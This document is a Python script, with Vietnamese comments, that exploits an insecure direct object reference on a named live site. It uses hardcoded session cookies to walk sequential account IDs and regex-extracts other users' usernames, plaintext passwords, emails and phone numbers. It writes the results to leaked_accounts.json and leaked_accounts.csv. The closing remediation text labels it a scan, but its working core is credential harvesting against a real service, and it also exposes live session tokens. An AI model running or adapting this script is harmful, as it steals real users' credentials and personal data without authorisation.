import requests
from urllib.parse import unquote
from bs4 import BeautifulSoup
import re
import time
import random
import json

def test_idor_shopty(base_url, cookies, start_id, max_test=50):
    """
    Test IDOR trên shopty.vn
    Endpoint: /tai-khoan/thong-tin/{id}
    """
    print("="*70)
    print("IDOR VULNERABILITY TEST - SHOPTY.VN")
    print("="*70)
    print(f"\nTarget: {base_url}/tai-khoan/thong-tin/{{id}}")
    print(f"Starting ID: {start_id}")
    print(f"Max test: {max_test} IDs")
    
    # Decode cookies
    decoded_cookies = {}
    for key, value in cookies.items():
        decoded_cookies[key] = unquote(value)
    
    # Setup session
    session = requests.Session()
    session.cookies.update(decoded_cookies)
    session.headers.update({
        'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36',
        'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8',
        'Accept-Language': 'vi-VN,vi;q=0.9,en-US;q=0.8',
        'Referer': f'{base_url}/account/profile',
    })
    
    # Generate test IDs around the known ID
    test_ids = []
    
    # IDs trước known ID
    for i in range(20, 0, -1):
        test_ids.append(start_id - i)
    
    # Known ID
    test_ids.append(start_id)
    
    # IDs sau known ID
    for i in range(1, 31):
        test_ids.append(start_id + i)
    
    # Limit
    test_ids = [id for id in test_ids if id > 0][:max_test]
    
    print(f"\n📊 Testing {len(test_ids)} IDs")
    print(f"   Range: {min(test_ids)} → {max(test_ids)}")
    
    # Results
    accessible_ids = []
    leaked_accounts = []
    own_id = start_id
    
    print("\n" + "─"*70)
    print("SCANNING...")
    print("─"*70 + "\n")
    
    for test_id in test_ids:
        url = f"{base_url}/tai-khoan/thong-tin/{test_id}"
        
        try:
            response = session.get(url, timeout=10, allow_redirects=True)
            
            # Check status
            if response.status_code == 200:
                # Not redirected to login
                if 'login' not in response.url.lower():
                    accessible_ids.append(test_id)
                    
                    # Check for sensitive info
                    keywords = [
                        'username', 'password', 'tài khoản', 'mật khẩu',
                        'user', 'pass', 'tk', 'mk'
                    ]
                    
                    has_sensitive = any(kw in response.text.lower() for kw in keywords)
                    
                    if has_sensitive:
                        # Extract credentials
                        soup = BeautifulSoup(response.text, 'html.parser')
                        text = soup.get_text()
                        
                        creds = {
                            'id': test_id,
                            'url': url,
                            'username': None,
                            'password': None,
                            'email': None,
                            'phone': None,
                            'is_own': (test_id == own_id),
                        }
                        
                        # Extract username
                        username_patterns = [
                            r'(?:tài khoản|username|user|tk|acc)[\s:：]+([^\s\n\r<>|,;]+)',
                            r'<strong>.*?(?:tài khoản|username).*?</strong>[\s:：]*([^\s\n\r<>|,;]+)',
                            r'User[\s:：]+([^\s\n\r<>|,;]+)',
                        ]
                        
                        for pattern in username_patterns:
                            match = re.search(pattern, text, re.IGNORECASE)
                            if match:
                                value = match.group(1).strip()
                                if 3 < len(value) < 50 and not value.lower() in ['khoản', 'account']:
                                    creds['username'] = value
                                    break
                        
                        # Extract password
                        password_patterns = [
                            r'(?:mật khẩu|password|pass|mk|pwd)[\s:：]+([^\s\n\r<>|,;]+)',
                            r'<strong>.*?(?:mật khẩu|password).*?</strong>[\s:：]*([^\s\n\r<>|,;]+)',
                            r'Pass(?:word)?[\s:：]+([^\s\n\r<>|,;]+)',
                        ]
                        
                        for pattern in password_patterns:
                            match = re.search(pattern, text, re.IGNORECASE)
                            if match:
                                value = match.group(1).strip()
                                if 3 < len(value) < 50 and not value.lower() in ['khẩu', 'password']:
                                    creds['password'] = value
                                    break
                        
                        # Extract email
                        email_match = re.search(r'([a-zA-Z0-9._%+-]+@[a-zA-Z0-9.-]+\.[a-zA-Z]{2,})', text)
                        if email_match:
                            creds['email'] = email_match.group(1)
                        
                        # Extract phone
                        phone_match = re.search(r'\b(0[0-9]{9,10})\b', text)
                        if phone_match:
                            creds['phone'] = phone_match.group(1)
                        
                        # Only save if has credentials
                        if creds['username'] or creds['password']:
                            leaked_accounts.append(creds)
                            
                            # Print result
                            indicator = "👤" if test_id == own_id else "🚨"
                            ownership = "(YOUR ACCOUNT)" if test_id == own_id else "(OTHER USER)"
                            
                            print(f"{indicator} ID {test_id} {ownership}")
                            print(f"   Username: {creds['username'] or 'N/A'}")
                            print(f"   Password: {creds['password'] or 'N/A'}")
                            print(f"   Email: {creds['email'] or 'N/A'}")
                            print(f"   Phone: {creds['phone'] or 'N/A'}")
                            print()
                            
                            # Save HTML for first few
                            if len(leaked_accounts) <= 5:
                                filename = f'order_{test_id}.html'
                                with open(filename, 'w', encoding='utf-8') as f:
                                    f.write(response.text)
                                print(f"   💾 Saved: {filename}\n")
                        else:
                            print(f"⚠️  ID {test_id}: Accessible but no credentials found")
                    else:
                        print(f"✓ ID {test_id}: Accessible (no sensitive data)")
                else:
                    print(f"🔒 ID {test_id}: Redirect to login")
            
            elif response.status_code == 404:
                pass  # Silent
            
            elif response.status_code == 403:
                print(f"🚫 ID {test_id}: 403 Forbidden")
            
            # Progress
            if test_id % 10 == 0:
                progress = test_ids.index(test_id) + 1
                print(f"📈 Progress: {progress}/{len(test_ids)} - Found {len(leaked_accounts)} accounts")
            
            # Random delay
            time.sleep(random.uniform(0.4, 0.9))
            
        except requests.exceptions.Timeout:
            print(f"⏱️  ID {test_id}: Timeout")
        except Exception as e:
            print(f"⚠️  ID {test_id}: {type(e).__name__}")
    
    # Summary
    print("\n" + "="*70)
    print("SCAN RESULTS")
    print("="*70)
    print(f"\nTotal IDs tested: {len(test_ids)}")
    print(f"Accessible IDs: {len(accessible_ids)}")
    print(f"Leaked accounts: {len(leaked_accounts)}")
    
    # Analyze vulnerability
    other_users = [acc for acc in leaked_accounts if not acc['is_own']]
    
    if len(other_users) > 0:
        print("\n" + "🚨"*35)
        print("⚠️  CRITICAL IDOR VULNERABILITY DETECTED!")
        print("🚨"*35)
        print(f"\nYou can access {len(other_users)} accounts of OTHER USERS!")
        print("\nLeaked accounts:")
        for acc in other_users[:10]:
            print(f"\n  ID {acc['id']}:")
            print(f"    Username: {acc['username']}")
            print(f"    Password: {acc['password']}")
            print(f"    Email: {acc['email'] or 'N/A'}")
            print(f"    Phone: {acc['phone'] or 'N/A'}")
        
        if len(other_users) > 10:
            print(f"\n  ... and {len(other_users) - 10} more accounts")
        
        print("\n" + "="*70)
        print("IMPACT ASSESSMENT")
        print("="*70)
        print("""
SEVERITY: CRITICAL 🔴

IMPACT:
- Attacker can access game accounts of ALL users
- Username and password are exposed
- Personal information (email, phone) leaked
- Complete breach of user privacy
- Violation of data protection regulations

IMMEDIATE ACTIONS REQUIRED:
1. 🚨 SHUT DOWN THE WEBSITE IMMEDIATELY
2. 📧 Notify affected users (GDPR requirement)
3. 🔐 Force password reset for all users
4. 💾 Backup database before fixing
5. 🔧 Implement proper authorization checks
6. 📝 Report to authorities if required by law
7. 🔍 Check logs for previous exploitation

FIX REQUIRED:
Backend must verify that current user owns the requested resource:
    if (order.user_id !== current_user.id) {
        return 403 Forbidden;
    }
        """)
    else:
        print("\n✅ NO IDOR VULNERABILITY DETECTED")
        print("   - You can only access your own account")
        print("   - Other user accounts are protected")
        print("   - Website has proper authorization checks")
    
    # Save results
    if leaked_accounts:
        # JSON
        with open('leaked_accounts.json', 'w', encoding='utf-8') as f:
            json.dump(leaked_accounts, f, indent=2, ensure_ascii=False)
        print("\n💾 Results saved to: leaked_accounts.json")
        
        # CSV
        import csv
        with open('leaked_accounts.csv', 'w', newline='', encoding='utf-8') as f:
            fieldnames = ['id', 'username', 'password', 'email', 'phone', 'is_own']
            writer = csv.DictWriter(f, fieldnames=fieldnames)
            writer.writeheader()
            for acc in leaked_accounts:
                writer.writerow({k: acc.get(k, '') for k in fieldnames})
        print("💾 Results saved to: leaked_accounts.csv")
    
    return leaked_accounts


# ==================== MAIN ====================
if __name__ == "__main__":
    print("""
╔══════════════════════════════════════════════════════════════╗
║              IDOR VULNERABILITY SCANNER                      ║
║              Shopty.vn - Final Version                       ║
╚══════════════════════════════════════════════════════════════╝
    """)
    
    BASE_URL = "https://shopty.vn"
    
    # Cookies của bạn
    COOKIES = {
        'laravel_session': 'eyJpdiI6InhsREJGVVlvcEs5b0dQMi8xV2Z4Q0E9PSIsInZhbHVlIjoiTEJyTkFBR2NwN1lqMzB5bnNSSXNuWDdHMkhFMnFhRW5VU3cvK1lNWUtuWkZ1c2JkNFc2bkFmeVpnT1BYQjFvMnZ2V00zSlBGOWJwU0dVRnY1REs3UG43SU5jN1hBV25FWlJDTXRGSkNoekFhSWpGdU84NjlVdU0xVGx3THJWdm8iLCJtYWMiOiJiOTc0OTM4M2Q2YzU1MmQyNzJjYjdjZDA5NDExOWYyZDE2ZGRkODU5OGJiYTRhZTAzMjIxZGY3ZTY4NWM5YTFmIiwidGFnIjoiIn0%3D',
        'XSRF-TOKEN': 'eyJpdiI6InovUGUrWWhSWDVMOEtkeDd2UER3Q3c9PSIsInZhbHVlIjoiN3FBdG5PYWZxdThhVTF0UGE5MFdVZ0g2eFQ3RzRscHdwTDdOM2xPZlZNb1kyMDQweExLcWphWDZKS1IyeElETWFDQjhhK0NFWHkzYmhLdWYzU2lUdjF1emVPNmRMM0pHTHJVZmR1OVhrZmlWb1ZxRXFraVF4T2xCSlhzdUlSdDMiLCJtYWMiOiIxODJiNGU0YmIxY2RhZjE4OTcwOTFiOWVmMzk1N2NkMDIzYTZjN2JkM2Y3ODRmZjU0NjZlNjQzNzA3YTQ0Nzg0IiwidGFnIjoiIn0%3D',
    }
    
    # ID đơn hàng của bạn
    YOUR_ORDER_ID = 80350
    
    print(f"\n🎯 Configuration:")
    print(f"   Target: {BASE_URL}")
    print(f"   Your Order ID: {YOUR_ORDER_ID}")
    print(f"   Endpoint: /tai-khoan/thong-tin/{{id}}")
    
    confirm = input(f"\n⚠️  Ready to test? This will check ~50 IDs. Continue? (y/n): ")
    
    if confirm.lower() != 'y':
        print("\n❌ Scan cancelled")
        exit(0)
    
    # Run scan
    print("\n🚀 Starting scan...\n")
    leaked = test_idor_shopty(BASE_URL, COOKIES, YOUR_ORDER_ID, max_test=50)
    
    print("\n" + "="*70)
    print("✅ SCAN COMPLETE")
    print("="*70)
    
    if len(leaked) > 1:  # More than just your own account
        print("\n⚠️  VULNERABILITY CONFIRMED!")
        print(f"   Found {len(leaked)} accessible accounts")
        print("\n📁 Check these files:")
        print("   - leaked_accounts.json")
        print("   - leaked_accounts.csv")
        print("   - order_*.html")
    else:
        print("\n✅ Website appears secure")
        print("   No unauthorized access detected")